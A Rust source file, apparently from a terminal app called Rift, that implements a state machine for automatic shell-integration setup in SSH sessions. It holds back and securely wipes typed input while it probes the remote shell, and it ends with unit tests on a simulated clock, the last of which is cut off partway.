//! Automatic shell integration setup of one SSH session, as a state machine
//! without UI or network: it is told what the user types, what the server
//! answered and how late it is, and returns the bytes to write to the shell.
//!
//! The flow, each step with its own time limit:
//!
//! 1. Ask the server for the login shell (separate exec channel) and wait
//!    until the output has been quiet for a moment, i.e. the prompt is there.
//! 2. Type the probe line (see `crate::shell_integration`), which reports the
//!    running shell and then reads one line.
//! 3. Answer it with the snippet for that shell and wait for the prompt that
//!    carries Rift's marks.
//!
//! Meanwhile input is held back and written afterwards, in order and
//! unchanged. Without that, a key typed before the probe could end up in front
//! of it on the same line, and one typed after it would be read by the probe in
//! place of Rift's answer. Every way the setup can end releases the held input,
//! and nobody has to wait for long: before the probe it takes [`HOLD_LIMIT`] at
//! most, and Ctrl+C ends the wait at once.
//!
//! The output can also pause because something asks for a password. The probe
//! must not end up there, so the line with the cursor is checked first
//! ([`asks_something`]). Whoever types early may be answering such a question,
//! therefore held input needs a line that looks like a prompt ([`is_prompt`]).
//! Should the probe get no report all the same, the held lines are only written
//! at a recognisable prompt, see [`Setup::flush_checked`].
//!
//! A command that only opens a shell of another user (`sudo su -`, see
//! `super::switch`) starts over with a fresh shell without hooks, so the setup
//! runs there as well ([`Opening`]). What differs: a password is usually asked
//! first. Until the probe is typed, input therefore goes straight through, and
//! the probe needs a line that looks like a prompt at which nobody typed. A
//! question only means to wait longer.
//!
//! Held input may be a password. It is never logged, wiped from memory when it
//! was written or dropped, and never carried over to another session.

use std::time::{Duration, Instant};

use zeroize::{Zeroize as _, Zeroizing};

use super::core::TermCore;
use super::input::{PASTE_END, PASTE_START};
use crate::shell_integration::{self, Probe, Shell};

/// How long the output must be quiet before the probe is typed.
const QUIET: Duration = Duration::from_millis(400);
/// Give up if the probe could not be typed by then (endless login output).
const SETUP_DEADLINE: Duration = Duration::from_secs(20);
/// Longest wait between the first held key and the probe. An ordinary login is
/// through in about a second. A server that asks something instead (a new
/// password, a menu) must get its answer soon, so the setup is skipped then.
const HOLD_LIMIT: Duration = Duration::from_secs(3);
/// Give up on the shell of another user if its prompt did not come by then. Long,
/// because the question for the password may stand there for a while (sudo
/// itself gives up after five minutes).
const SWITCH_DEADLINE: Duration = Duration::from_secs(10 * 60);
/// Nobody typed for this long at a prompt: whatever was sent before it has been
/// read, or it would have been echoed by now.
const REST: Duration = Duration::from_secs(1);
/// Entries of [`Sent`] kept at most; more count together.
const MAX_SENT: usize = 256;
/// How long the probe may take to report when nobody is waiting.
const READY_DEADLINE: Duration = Duration::from_secs(8);
/// The same while input is held. The report needs one round trip to a shell
/// that has already shown its prompt, so this still covers slow links.
const READY_DEADLINE_HELD: Duration = Duration::from_secs(4);
/// How long the snippet may take to bring back a prompt with marks.
const PROMPT_DEADLINE: Duration = Duration::from_secs(3);
/// After the line that releases the probe: the shell is back once its output
/// paused this long, or after [`SETTLE_MAX`] if it prints nothing.
const SETTLE: Duration = Duration::from_millis(150);
const SETTLE_MAX: Duration = Duration::from_secs(1);
/// Input held at most. More than this is a large paste, which is written rather
/// than kept, and the setup is given up.
const MAX_HELD: usize = 64 * 1024;
/// Input held for longer than this is worth a hint on screen.
const HINT_AFTER: Duration = Duration::from_millis(300);
/// Characters a shell prompt usually ends with: the classic ones, and those of
/// common themes (starship, pure, oh-my-zsh, lambda). With another last
/// character the setup still runs, only not for somebody who types early.
const PROMPT_ENDS: &[char] = &[
    '$', '#', '%', '>', '\u{276F}', '\u{279C}', '\u{3BB}', '\u{BB}', '\u{203A}', '\u{2192}',
    '\u{25B6}', '\u{E0B0}',
];
/// Words of a question for a secret, in lower case. They count wherever they
/// stand in the line.
const SECRET_WORDS: &[&str] = &[
    "password",
    "passphrase",
    "passcode",
    "passwort",
    "kennwort",
    "verification code",
    "one-time",
    "einmalcode",
    "einmalpasswort",
    "sicherheitscode",
    "best\u{e4}tigungscode",
];
/// Short ones, which are also names of folders and hosts (`~/code$ `). They do
/// not count in front of a character that only a shell prompt ends with.
const SHORT_SECRET_WORDS: &[&str] = &["pin", "code", "otp", "token", "tan", "2fa", "totp"];
/// What `su` asks (PAM's text), without the colon. sudo is known by its name in
/// front. In another language the history of that root shell stays off.
const PASSWORD_PROMPTS: &[&str] = &[
    "password",
    "passwort",
    "kennwort",
    "mot de passe",
    "contrase\u{f1}a",
    "senha",
    "palavra-passe",
    "wachtwoord",
    "has\u{142}o",
    "\u{43f}\u{430}\u{440}\u{43e}\u{43b}\u{44c}",
    "\u{5bc6}\u{7801}",
    "\u{5bc6}\u{78bc}",
    "\u{30d1}\u{30b9}\u{30ef}\u{30fc}\u{30c9}",
    "\u{c554}\u{d638}",
];
/// How a question for yes or no begins its choices, in English and German.
const YES_NO: &[&str] = &["[y/", "(y/", "[j/", "(j/", "(yes/", "(ja/"];
/// What Ctrl+C sends.
const CTRL_C: &[u8] = b"\x03";

/// Bytes to write to the shell now (often none). Wiped when dropped.
pub type Write = Zeroizing<Vec<u8>>;

/// Whether the cursor's line looks like a question: a secret, a menu, yes or no.
fn asks_something(line: &str) -> bool {
    let line = line.trim().to_lowercase();
    // `>` also ends the prompts of menus and other programs.
    let shell = line.ends_with(PROMPT_ENDS) && !line.ends_with('>');
    // The last two are the wide forms of Chinese and Japanese.
    line.ends_with([':', '?', '\u{FF1A}', '\u{FF1F}'])
        || SECRET_WORDS.iter().any(|w| line.contains(w))
        || (!shell
            && line
                .split(|c: char| !c.is_alphanumeric())
                .any(|w| SHORT_SECRET_WORDS.contains(&w)))
        || YES_NO.iter().any(|w| line.contains(w))
}

/// Whether the line as a whole is a password prompt of sudo, su or doas. Anything
/// else may be the prompt of a shell that only looks like a question. `*` is
/// what some of them show for each letter.
fn is_password_prompt(line: &str) -> bool {
    let line = line.trim().trim_end_matches('*').trim_end().to_lowercase();
    let Some(text) = line.strip_suffix([':', '\u{FF1A}']) else {
        return false;
    };
    let text = text.trim_end();
    if text.contains(PROMPT_ENDS) {
        return false;
    }
    PASSWORD_PROMPTS.contains(&text)
        || text.starts_with("[sudo] ")
        || text.starts_with("[sudo: ")
        || (text.starts_with("doas (") && text.ends_with(") password"))
}

/// Whether the cursor's line looks like a shell prompt. The default theme of
/// oh-my-zsh has its arrow at the start and the folder behind it.
fn is_prompt(line: &str) -> bool {
    let line = line.trim();
    !asks_something(line) && (line.ends_with(PROMPT_ENDS) || line.starts_with('\u{279C}'))
}

/// [`is_prompt`] without doubt, for a moment in which `sudo` may ask for a
/// password in words Rift does not know. Either a line editor is at work, which
/// is what turns on `bracketed` paste, or the line ends like the prompt of a
/// plain shell. Questions end in neither way.
fn is_surely_prompt(line: &str, bracketed: bool) -> bool {
    is_prompt(line) && (bracketed || line.trim_end().ends_with(['$', '#', '%']))
}

/// Where `part` occurs last in `bytes`.
fn find_last(bytes: &[u8], part: &[u8]) -> Option<usize> {
    bytes.windows(part.len()).rposition(|w| w == part)
}

/// Nothing to write for now.
fn nothing() -> Write {
    Write::default()
}

/// Where the setup is.
enum Stage {
    /// Not running: input goes straight through.
    Off,
    /// Waiting for the login shell's name and for the output to pause.
    Login { shell: Option<Shell> },
    /// A command opens the shell of another user. Input goes straight through.
    Opening(Opening),
    /// The probe is typed, its report is due.
    Probed(Option<Probe>),
    /// The snippet is sent, the prompt with marks is due.
    Answered,
    /// The probe got its line without a setup; the shell's prompt is due.
    /// `reported`: it did run in a shell, so that a shell gets the input.
    Releasing { reported: bool },
}

/// Waiting for the prompt behind a switch, and what was typed meanwhile. The
/// shell must be ready for the probe: at its prompt, with an empty line, and not
/// in a program that was started there and has a prompt too (`psql`).
#[derive(Default)]
struct Opening {
    /// Output generation `prompt` and `question` are from.
    seen: Option<u64>,
    /// The cursor's line, if it looks like a prompt.
    prompt: Option<String>,
    /// Something asks. The next Enter is the answer.
    question: bool,
    /// The cursor's line is a known password prompt that got no answer yet.
    password: bool,
    /// The row the last answer was typed on. A question there is the same one.
    answered: Option<i32>,
    row: Option<i32>,
    /// Nothing was entered but the switch and answers to password prompts, so
    /// this surely is the shell it opened. Prompts look alike and prove nothing.
    proven: bool,
    /// Characters were typed since the last Enter.
    unsent: bool,
    /// Enter was pressed although nothing asked, so a command may run. From now
    /// on only the prompt it was entered at (`own`) will do, and if that was not
    /// on screen yet, none.
    ran: bool,
    own: Option<String>,
}

/// Enter and the other common keys that end a line (Ctrl+C, J, O). Not all: what
/// must not miss one has to ask [`only_edits`] as well.
fn ends_line(b: u8) -> bool {
    matches!(b, b'\r' | b'\n' | 0x03 | 0x0f)
}

/// Whether `bytes` are text, Enter and keys that are known to only edit a line or
/// recall one. Every other key may run the line, depending on the shell.
fn only_edits(bytes: &[u8]) -> bool {
    let mut rest = bytes;
    while let Some((&b, after)) = rest.split_first() {
        rest = match (b, after) {
            // Arrows, Home, End, Delete, paste markers: `ESC [ 1 ; 5 D`.
            (0x1b, [b'[', keys @ ..]) => {
                let end = keys
                    .iter()
                    .position(|b| !b.is_ascii_digit() && *b != b';')
                    .filter(|&at| matches!(keys[at], b'A'..=b'D' | b'F' | b'H' | b'Z' | b'~'));
                match end {
                    Some(at) => &keys[at + 1..],
                    None => return false,
                }
            }
            (0x1b, [b'O', b'A'..=b'D' | b'F' | b'H', keys @ ..]) => keys,
            // Ctrl+A to F, H, Tab, K, L, N, P, R, U, W, Y.
            (
                0x01..=0x06 | 0x08 | 0x09 | 0x0b | 0x0c | 0x0e | 0x10 | 0x12 | 0x15 | 0x17 | 0x19,
                _,
            )
            | (b'\r' | b'\n' | 0x20.., _) => after,
            _ => return false,
        };
    }
    true
}

impl Opening {
    /// Takes note of input, which may be a password: only of its kind.
    fn typed(&mut self, bytes: &[u8]) {
        for b in bytes {
            let enter = ends_line(*b);
            // Not only Enter: every key may run a line in some line editor.
            self.proven &= self.password;
            if enter {
                self.password = false;
            }
            if !self.question {
                if !self.ran && !self.unsent {
                    self.own = self.prompt.take();
                }
                self.ran |= enter;
            } else if enter {
                self.question = false;
                self.answered = self.row;
            }
            self.unsent = !enter;
        }
    }
}

/// Input that went to the shell without a running setup: never what, only when
/// and how many lines.
#[derive(Clone, Copy)]
struct Sent {
    at: Instant,
    lines: usize,
    /// It did not end with a line.
    rest: bool,
    /// It has keys that may have run a line unnoticed, see [`only_edits`].
    odd: bool,
}

/// What was sent since the prompt. Decides whether a command that begins is the
/// only thing the user entered there ([`Self::proves`]). A line sent ahead of or
/// right behind it could be read by the shell it opens.
#[derive(Default)]
struct Log {
    sent: Vec<Sent>,
    /// When that prompt came.
    shown: Option<Instant>,
    /// Everything sent before that prompt was read by then.
    clean: bool,
}

impl Log {
    fn add(&mut self, bytes: &[u8], at: Instant) {
        let mut sent = Sent {
            at,
            lines: bytes.iter().filter(|b| ends_line(**b)).count(),
            rest: bytes.last().is_some_and(|b| !ends_line(*b)),
            odd: !only_edits(bytes),
        };
        if self.sent.len() >= MAX_SENT
            && let Some(last) = self.sent.pop()
        {
            sent.lines += last.lines;
            sent.odd |= last.odd;
        }
        self.sent.push(sent);
    }

    /// `sent` is one line and nothing after it.
    fn one_line(sent: &[Sent]) -> bool {
        sent.iter().map(|s| s.lines).sum::<usize>() == 1 && sent.last().is_some_and(|s| !s.rest)
    }

    /// Whether the command that began at `ran` is the line in `sent` and leaves
    /// nothing else to read.
    fn proves(&self, sent: &[Sent], ran: Option<Instant>) -> bool {
        let (Some(first), Some(last), Some(shown)) = (sent.first(), sent.last(), self.shown) else {
            return false;
        };
        (self.clean || first.at >= shown + REST)
            && Self::one_line(sent)
            && sent.iter().all(|s| !s.odd)
            && ran.is_none_or(|ran| ran >= last.at)
    }

    /// Goes on to the prompt shown now.
    fn follow(&mut self, term: &mut TermCore) {
        for asked in term.take_asked() {
            let before = self.sent.partition_point(|s| s.at < asked.at);
            self.clean = self.proves(&self.sent[..before], asked.ran);
            self.sent.drain(..before);
            self.shown = Some(asked.at);
        }
    }

    /// Starts over at the prompt shown now, after a setup. `clean`: that one is
    /// the first of its shell, and all input was held until then.
    fn restart(&mut self, term: &mut TermCore, clean: bool) {
        let shown = term.take_asked().back().map(|a| a.at);
        *self = Self {
            sent: Vec::new(),
            shown,
            clean: clean && shown.is_some(),
        };
    }
}

/// The setup of one session. See the module text.
pub struct Setup {
    stage: Stage,
    /// The block that opened the shell this is for, `None` for the login shell.
    switch: Option<u64>,
    /// It surely is the login shell or the one that block opened, see
    /// [`Opening::proven`].
    sure: bool,
    /// When the current stage began.
    since: Instant,
    /// Output generation before the session's first output.
    before: u64,
    /// Last seen output generation, and when it changed.
    generation: u64,
    changed: Instant,
    /// Input to write once the setup is over, and when its first byte came.
    held: Write,
    first_key: Option<Instant>,
    /// Input written without a running setup.
    log: Log,
    /// Part of the held input was dropped, see [`Self::lost_input`].
    lost: bool,
}

impl Setup {
    /// No setup for this session.
    pub fn off() -> Self {
        Self::new(Stage::Off, Instant::now())
    }

    /// A setup that begins now, right after login. `generation` is the
    /// terminal's output generation before this session wrote anything (not 0
    /// after a reconnect, which keeps the screen).
    pub fn start(now: Instant, generation: u64) -> Self {
        Self {
            before: generation,
            generation,
            ..Self::new(Stage::Login { shell: None }, now)
        }
    }

    fn new(stage: Stage, now: Instant) -> Self {
        Self {
            stage,
            switch: None,
            sure: false,
            since: now,
            before: 0,
            generation: 0,
            changed: now,
            held: nothing(),
            first_key: None,
            log: Log::default(),
            lost: false,
        }
    }

    /// Whether the setup still runs. Input is held then, except while the shell
    /// of another user opens.
    pub fn active(&self) -> bool {
        !matches!(self.stage, Stage::Off)
    }

    /// Whether input has been waiting long enough to say so on screen.
    pub fn shows_hint(&self, now: Instant) -> bool {
        self.active() && self.first_key.is_some_and(|t| now - t >= HINT_AFTER)
    }

    /// Whether part of the held input was dropped because nothing looked like a
    /// shell. Stays true until the user types again, so it can be shown.
    pub fn lost_input(&self) -> bool {
        self.lost
    }

    /// Screenshot tour only: ends the setup as if input had been dropped.
    #[cfg(feature = "audit-tour")]
    pub fn tour_lose_input(&mut self) {
        self.cancel();
        self.lost = true;
    }

    /// Takes user input (keys, paste, macros) and returns what to write now:
    /// the input itself without a running setup, otherwise usually nothing.
    pub fn input(&mut self, bytes: Vec<u8>, now: Instant) -> Write {
        let bytes = Zeroizing::new(bytes);
        self.lost = false;
        match &mut self.stage {
            Stage::Off => {
                self.log.add(&bytes, now);
                return bytes;
            }
            Stage::Opening(opening) => {
                opening.typed(&bytes);
                return bytes;
            }
            _ => {}
        }
        self.first_key.get_or_insert(now);
        self.hold(&bytes);
        // Ctrl+C means "let me in now", and a large paste is not worth keeping.
        if bytes.as_slice() == CTRL_C || self.held.len() > MAX_HELD {
            return self.give_up(now);
        }
        nothing()
    }

    /// Appends to the held input. A `Vec` that grows leaves its old memory
    /// behind as it is, so the old buffer is replaced and wiped here.
    fn hold(&mut self, bytes: &[u8]) {
        let len = self.held.len() + bytes.len();
        if len > self.held.capacity() {
            let mut larger = Zeroizing::new(Vec::with_capacity((len * 2).max(1024)));
            larger.extend_from_slice(&self.held);
            self.held = larger;
        }
        self.held.extend_from_slice(bytes);
    }

    /// Stops the setup early. Before the probe that is immediate. Once the
    /// probe is typed, it first has to get the line it waits for, otherwise it
    /// would read the user's input; `tick` writes the rest when it is through.
    fn give_up(&mut self, now: Instant) -> Write {
        match &mut self.stage {
            Stage::Login { .. } | Stage::Opening(_) => self.finish(),
            Stage::Probed(probe) => {
                let line = shell_integration::reply_to_timeout(probe).unwrap_or_default();
                self.go(Stage::Releasing { reported: false }, now);
                Zeroizing::new(line.into())
            }
            // Already on the way back to the prompt, which takes a moment.
            Stage::Off | Stage::Answered | Stage::Releasing { .. } => nothing(),
        }
    }

    /// The session ended or starts over: forget everything, write nothing.
    pub fn cancel(&mut self) {
        self.lost = false;
        self.finish().zeroize();
    }

    /// Shell integration was switched off: no setup in the shell of another user,
    /// as long as nothing was typed for it yet.
    pub fn skip_switch(&mut self, term: &mut TermCore) {
        term.take_switch();
        if matches!(self.stage, Stage::Opening(_)) {
            self.finish();
            self.log = Log::default();
        }
    }

    /// The login shell's path, or `None` if the server did not tell.
    pub fn login_shell(&mut self, path: Option<&str>) -> Write {
        let found = path.and_then(Shell::from_login);
        match &mut self.stage {
            Stage::Login { shell } if found.is_some() => {
                *shell = found;
                nothing()
            }
            Stage::Login { .. } => self.finish(),
            _ => nothing(),
        }
    }

    /// The probe's report arrived (or something that looks like one).
    pub fn report(&mut self, value: &str, term: &mut TermCore, now: Instant) -> Write {
        let Stage::Probed(probe) = &mut self.stage else {
            return nothing();
        };
        let nonce = shell_integration::new_nonce();
        let Some(mut reply) = shell_integration::reply_to_ready(probe, value, &nonce) else {
            return nothing();
        };
        // An empty line means that the running shell is not one Rift knows.
        let mut unknown = reply.trim().is_empty();
        let start = shell_integration::reports_start(value);
        match self.switch {
            None => term.set_shell_nonce(nonce, start),
            Some(_) if unknown => {}
            // The shell is gone, and the one outside has the snippet already.
            Some(id) if !term.enter_shell(id, nonce, self.sure, start) => {
                unknown = true;
                reply = "\n".into();
            }
            Some(_) => {}
        }
        let next = if unknown {
            Stage::Releasing { reported: true }
        } else {
            Stage::Answered
        };
        self.go(next, now);
        Zeroizing::new(reply.into_bytes())
    }

    /// Moves on with time and output. Call it every few dozen milliseconds
    /// while [`active`](Self::active), and after new output, which can also begin
    /// a setup (see [`Opening`]).
    pub fn tick(&mut self, term: &mut TermCore, now: Instant) -> Write {
        if self.generation != term.generation() {
            self.generation = term.generation();
            self.changed = now;
        }
        if !self.active() {
            self.log.follow(term);
            // Other lines may be commands for the new shell, and what runs there
            // at its first prompt is not known.
            if let Some(opened) = term.take_switch()
                && Log::one_line(&self.log.sent)
            {
                let opening = Opening {
                    proven: self.log.proves(&self.log.sent, Some(opened.at)),
                    ..Opening::default()
                };
                self.go(Stage::Opening(opening), now);
                self.switch = Some(opened.id);
                self.changed = now;
            }
        }
        let ran = self.active();
        let answered = matches!(self.stage, Stage::Answered);
        let out = self.step(term, now);
        if ran && !self.active() {
            let clean = answered && self.sure && term.open_prompt().is_some();
            self.log.restart(term, clean);
            if !out.is_empty() {
                self.log.add(&out, now);
            }
        }
        out
    }

    /// [`Self::tick`] for the current stage.
    fn step(&mut self, term: &mut TermCore, now: Instant) -> Write {
        match &self.stage {
            Stage::Off => nothing(),
            Stage::Opening(_) => self.wait_for_switch(term, now),
            Stage::Login { shell } => {
                let shell = *shell;
                self.wait_for_prompt(shell, term, now)
            }
            Stage::Probed(_) => self.wait_for_report(term, now),
            Stage::Answered => self.wait_for_marks(term, now),
            Stage::Releasing { reported } => {
                let reported = *reported;
                self.wait_for_shell(reported, term, now)
            }
        }
    }

    /// [`Stage::Login`]: types the probe once the prompt of `shell` is there.
    fn wait_for_prompt(
        &mut self,
        shell: Option<Shell>,
        term: &mut TermCore,
        now: Instant,
    ) -> Write {
        let held_long = self.first_key.is_some_and(|t| now - t >= HOLD_LIMIT);
        let late = now - self.since > SETUP_DEADLINE;
        // A shell with marks of its own (starship, fish 4) needs no setup, and a
        // full-screen program would get the probe as keys.
        if term.integrated() || term.alt_screen() || held_long || late {
            return self.finish();
        }
        // Quiet after some output: something waits for input now.
        if self.generation == self.before || now - self.changed < QUIET {
            return nothing();
        }
        let line = term.before_cursor();
        if asks_something(&line) {
            return self.finish();
        }
        if self.first_key.is_some() && !is_prompt(&line) {
            // An empty line is no prompt yet: the login is still busy, and
            // `HOLD_LIMIT` ends the wait.
            return if line.trim().is_empty() {
                nothing()
            } else {
                self.finish()
            };
        }
        // The server has not named the login shell yet.
        let Some(shell) = shell else {
            return nothing();
        };
        self.sure = true;
        self.type_probe(Some(shell), term, now)
    }

    /// [`Stage::Opening`]: types the probe once the new shell is at its prompt.
    fn wait_for_switch(&mut self, term: &mut TermCore, now: Instant) -> Write {
        let Stage::Opening(opening) = &mut self.stage else {
            return nothing();
        };
        // Over: a wrong password, or the new shell has marks of its own.
        let Some((line, row)) = self.switch.and_then(|id| term.switch_line(id)) else {
            return self.finish();
        };
        let blind = opening.ran && opening.own.is_none();
        if blind || term.alt_screen() || now - self.since > SWITCH_DEADLINE {
            return self.finish();
        }
        if opening.seen != Some(self.generation) {
            opening.seen = Some(self.generation);
            let line = line.trim();
            opening.prompt =
                is_surely_prompt(line, term.bracketed_paste()).then(|| line.to_string());
            if opening.prompt.is_some() {
                opening.question = false;
            } else if asks_something(line) && (row.is_none() || row != opening.answered) {
                opening.question = true;
            }
            opening.row = row;
            opening.password = opening.question && row.is_some() && is_password_prompt(line);
        }
        let ready = opening.prompt.is_some()
            && !opening.unsent
            && (!opening.ran || opening.prompt == opening.own);
        if !ready || now - self.changed < QUIET {
            return nothing();
        }
        self.sure = opening.proven;
        self.type_probe(None, term, now)
    }

    /// Types the probe for `shell` (`None`: not known) at the prompt.
    fn type_probe(&mut self, shell: Option<Shell>, term: &mut TermCore, now: Instant) -> Write {
        let probe = Probe::fresh();
        let line = probe.line(shell);
        // The terminal removes the echo of this line again.
        term.arm_erase(Some((
            line.trim_end().chars().count(),
            probe.token().to_string(),
        )));
        self.go(Stage::Probed(Some(probe)), now);
        Zeroizing::new(line.into_bytes())
    }

    /// [`Stage::Probed`]: gives up on a probe that does not report in time. The
    /// report itself comes through [`Self::report`].
    fn wait_for_report(&mut self, term: &mut TermCore, now: Instant) -> Write {
        // Whoever types later than the probe also waits that long at most, but
        // not longer than without typing.
        let held_long = self
            .first_key
            .is_some_and(|t| now - t.max(self.since) > READY_DEADLINE_HELD);
        let late = now - self.since > READY_DEADLINE;
        let gone = self.switch.is_some_and(|id| term.switch_line(id).is_none());
        if held_long || late || gone || term.alt_screen() {
            // Whatever ran instead of the probe keeps its echo.
            term.arm_erase(None);
            return self.give_up(now);
        }
        nothing()
    }

    /// [`Stage::Answered`]: done when the first prompt with marks is there. The
    /// limit is for a snippet that had no effect.
    fn wait_for_marks(&mut self, term: &mut TermCore, now: Instant) -> Write {
        let back = term.open_prompt().is_some();
        if back || term.alt_screen() || now - self.since > PROMPT_DEADLINE {
            return self.finish();
        }
        nothing()
    }

    /// [`Stage::Releasing`]: done when the shell printed something and paused,
    /// or after a moment without any output.
    fn wait_for_shell(&mut self, reported: bool, term: &mut TermCore, now: Instant) -> Write {
        term.arm_erase(None);
        let answered = self.changed > self.since && now - self.changed >= SETTLE;
        if !answered && now - self.since < SETTLE_MAX {
            return nothing();
        }
        if reported {
            self.finish()
        } else {
            self.flush_checked(&term.before_cursor())
        }
    }

    /// Ends the setup after a probe that never reported. Nobody knows what read
    /// it, so `line`, where the cursor is now, decides. At a shell prompt all of
    /// the input follows. Anywhere else the lines were typed for a screen that
    /// is gone and could be a password: only what stands before the first Enter
    /// is written, which runs nothing, and the rest is wiped.
    fn flush_checked(&mut self, line: &str) -> Write {
        let mut held = self.finish();
        let enter = held.iter().position(|b| matches!(b, b'\r' | b'\n'));
        if let Some(at) = enter.filter(|_| !is_prompt(line)) {
            let interrupt = held[at..].contains(&CTRL_C[0]);
            held[at..].zeroize();
            held.truncate(at);
            // Cut inside a paste: without its end marker the reader would take
            // everything typed from now on as part of the paste.
            if let Some(start) = find_last(&held, PASTE_START.as_bytes())
                && find_last(&held[start..], PASTE_END.as_bytes()).is_none()
            {
                held.extend_from_slice(PASTE_END.as_bytes());
            }
            // Ctrl+C was meant to end whatever is there, so it still goes out.
            if interrupt {
                held.extend_from_slice(CTRL_C);
            }
            self.lost = true;
        }
        held
    }

    /// Ends the setup and returns the held input.
    fn finish(&mut self) -> Write {
        self.stage = Stage::Off;
        self.switch = None;
        self.first_key = None;
        std::mem::take(&mut self.held)
    }

    /// Enters `stage`, whose time limits count from `now`.
    fn go(&mut self, stage: Stage, now: Instant) {
        self.stage = stage;
        self.since = now;
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const PROMPT: &[u8] = b"me@host:~$ ";

    fn ms(n: u64) -> Duration {
        Duration::from_millis(n)
    }

    /// A session driven by a fake clock.
    struct Sim {
        setup: Setup,
        term: TermCore,
        now: Instant,
        sent: Vec<u8>,
    }

    impl Sim {
        fn new() -> Self {
            let now = Instant::now();
            Self {
                setup: Setup::start(now, 0),
                term: TermCore::new(120, 24, 100),
                now,
                sent: Vec::new(),
            }
        }

        fn key(&mut self, bytes: &[u8]) {
            let out = self.setup.input(bytes.to_vec(), self.now);
            self.sent.extend_from_slice(&out);
        }

        /// Lets `time` pass in the steps the view uses.
        fn pass(&mut self, time: u64) {
            for _ in 0..time.div_ceil(50) {
                self.now += ms(50);
                self.term.blocks.ahead += ms(50);
                let out = self.setup.tick(&mut self.term, self.now);
                self.sent.extend_from_slice(&out);
            }
        }

        fn shell(&mut self, path: Option<&str>) {
            let out = self.setup.login_shell(path);
            self.sent.extend_from_slice(&out);
        }

        fn output(&mut self, bytes: &[u8]) {
            self.term.feed(bytes);
            // The terminal has a clock of its own.
            self.now = self.now.max(Instant::now() + self.term.blocks.ahead);
        }

        fn sent(&mut self) -> String {
            String::from_utf8(std::mem::take(&mut self.sent)).unwrap()
        }

        /// Up to the typed probe; returns its token.
        fn probed() -> (Self, String) {
            let mut s = Self::new();
            s.output(PROMPT);
            s.shell(Some("/bin/bash"));
            s.key(b"ls");
            s.pass(600);
            let sent = s.sent();
            let token = sent.split("RiftReady=").nth(1).expect("the probe");
            let token = token.split(',').next().unwrap().to_string();
            assert!(sent.ends_with('\r') && !sent.contains("ls\r"), "{sent:?}");
            (s, token)
        }

        fn report(&mut self, value: &str) -> String {
            let out = self.setup.report(value, &mut self.term, self.now);
            String::from_utf8(out.to_vec()).unwrap()
        }
    }

    /// The reported bug: typing right after login must not prevent the setup.
    #[test]
    fn input_waits_until_the_marked_prompt() {
        let (mut s, token) = Sim::probed();
        s.key(b" -l");
        s.key(b"\r");
        s.pass(200);
        assert_eq!(s.sent(), "");
        assert!(s.setup.shows_hint(s.now));
        let reply = s.report(&format!("{token},5.2,,"));
        assert!(reply.contains("__rift_si") && !reply.contains("ls -l"));
        s.pass(100);
        assert_eq!(s.sent(), "");
        // The prompt with marks is back: everything in order, once.
        s.output(b"\x1b]133;A\x07me@host:~$ \x1b]133;B\x07");
        s.pass(50);
        assert_eq!(s.sent(), "ls -l\r");
        assert!(!s.setup.active());
        s.key(b"x");
        assert_eq!(s.sent(), "x");
    }

    #[test]
    fn nothing_is_held_without_a_setup() {
        let mut s = Setup::off();
        let now = Instant::now();
        assert!(!s.active() && !s.shows_hint(now));
        assert_eq!(*s.input(b"ls\r".to_vec(), now), b"ls\r");
    }

    /// Every way to end before the probe writes the input at once.
    #[test]
    fn endings_before_the_probe_release_the_input() {
        // Exec channel failed, or a shell without a snippet.
        for shell in [None, Some("/bin/sh"), Some("")] {
            let mut s = Sim::new();
            s.key(b"ls\r");
            s.shell(shell);
            assert_eq!(s.sent(), "ls\r", "{shell:?}");
            assert!(!s.setup.active());
        }
        // Marks of its own, a full-screen program.
        for out in [&b"\x1b]133;A\x07$ \x1b]133;B\x07"[..], b"\x1b[?1049h"] {
            let mut s = Sim::new();
            s.key(b"ls\r");
            s.shell(Some("/bin/zsh"));
            s.output(out);
            s.pass(50);
            assert_eq!(s.sent(), "ls\r");
        }
    }

    /// A login that asks something is not locked out.
    #[test]
    fn a_question_at_login_gets_its_answer() {
        let mut s = Sim::new();
        s.output(b"Current password: ");
        s.pass(5000);
        s.key(b"old\r");
        assert_eq!(s.sent(), "old\r");
        // A menu that leaves the cursor on an empty line is not recognised as a
        // question, but the answer does not wait longer than the limit.
        let mut s = Sim::new();
        s.output(b"1) work\r\n2) home\r\n");
        s.pass(1000);
        s.key(b"old\r");
        s.pass(2900);
        assert_eq!(s.sent(), "");
        s.pass(100);
        assert_eq!(s.sent(), "old\r");
        // Too late for a setup now, even if the shell becomes known.
        s.shell(Some("/bin/bash"));
        s.pass(2000);
        assert_eq!(s.sent(), "");
    }

    /// The screen of a reused terminal is no prompt of the new session.
    #[test]
    fn a_reconnect_waits_for_new_output() {
        let mut s = Sim::new();
        s.output(b"\x1b]133;A\x07old $ \x1b]133;B\x07");
        s.term.new_session();
        s.setup = Setup::start(s.now, s.term.generation());
        s.shell(Some("/bin/bash"));
        s.pass(2000);
        assert_eq!(s.sent(), "");
        assert!(s.setup.active());
        s.output(PROMPT);
        s.pass(500);
        assert!(s.sent().contains("RiftReady"));
    }

    #[test]
    fn endless_login_output_ends_the_setup() {
        let mut s = Sim::new();
        s.shell(Some("/bin/bash"));
        for _ in 0..82 {
            s.output(b"line\r\n");
            s.pass(250);
        }
        assert!(!s.setup.active());
        assert_eq!(s.sent(), "");
    }

    #[test]
    fn a_silent_probe_is_released_before_the_input() {
        let (mut s, _) = Sim::probed();
        s.pass(3700);
        assert_eq!(s.sent(), "");
        s.pass(400);
        assert_eq!(s.sent(), "\n");
        // The shell prints its prompt, then the input follows.
        s.output(PROMPT);
        s.pass(100);
        assert_eq!(s.sent(), "");
        s.pass(150);
        assert_eq!(s.sent(), "ls");
        assert!(!s.setup.active());
    }

    /// Nobody types: the probe has longer, and nothing but the line is sent.
    #[test]
    fn a_silent_probe_without_input() {
        let mut s = Sim::new();
        s.output(PROMPT);
        s.shell(Some("/usr/bin/fish"));
        s.pass(500);
        assert!(s.sent().contains("RiftReady"));
        s.pass(7800);
        assert_eq!(s.sent(), "");
        s.pass(2000);
        assert_eq!(s.sent(), "\n");
        assert!(!s.setup.active());
    }

    #[test]
    fn an_unknown_running_shell_gets_an_empty_line_then_the_input() {
        let (mut s, token) = Sim::probed();
        assert_eq!(s.report(&format!("{token},,,")), "\n");
        s.output(PROMPT);
        s.pass(250);
        assert_eq!(s.sent(), "ls");
    }

    /// Only the report with the token of this probe counts, and only once.
    #[test]
    fn foreign_reports_change_nothing() {
        let (mut s, token) = Sim::probed();
        assert_eq!(s.report("0000,5.2,,"), "");
        assert_eq!(s.report("5.2,,"), "");
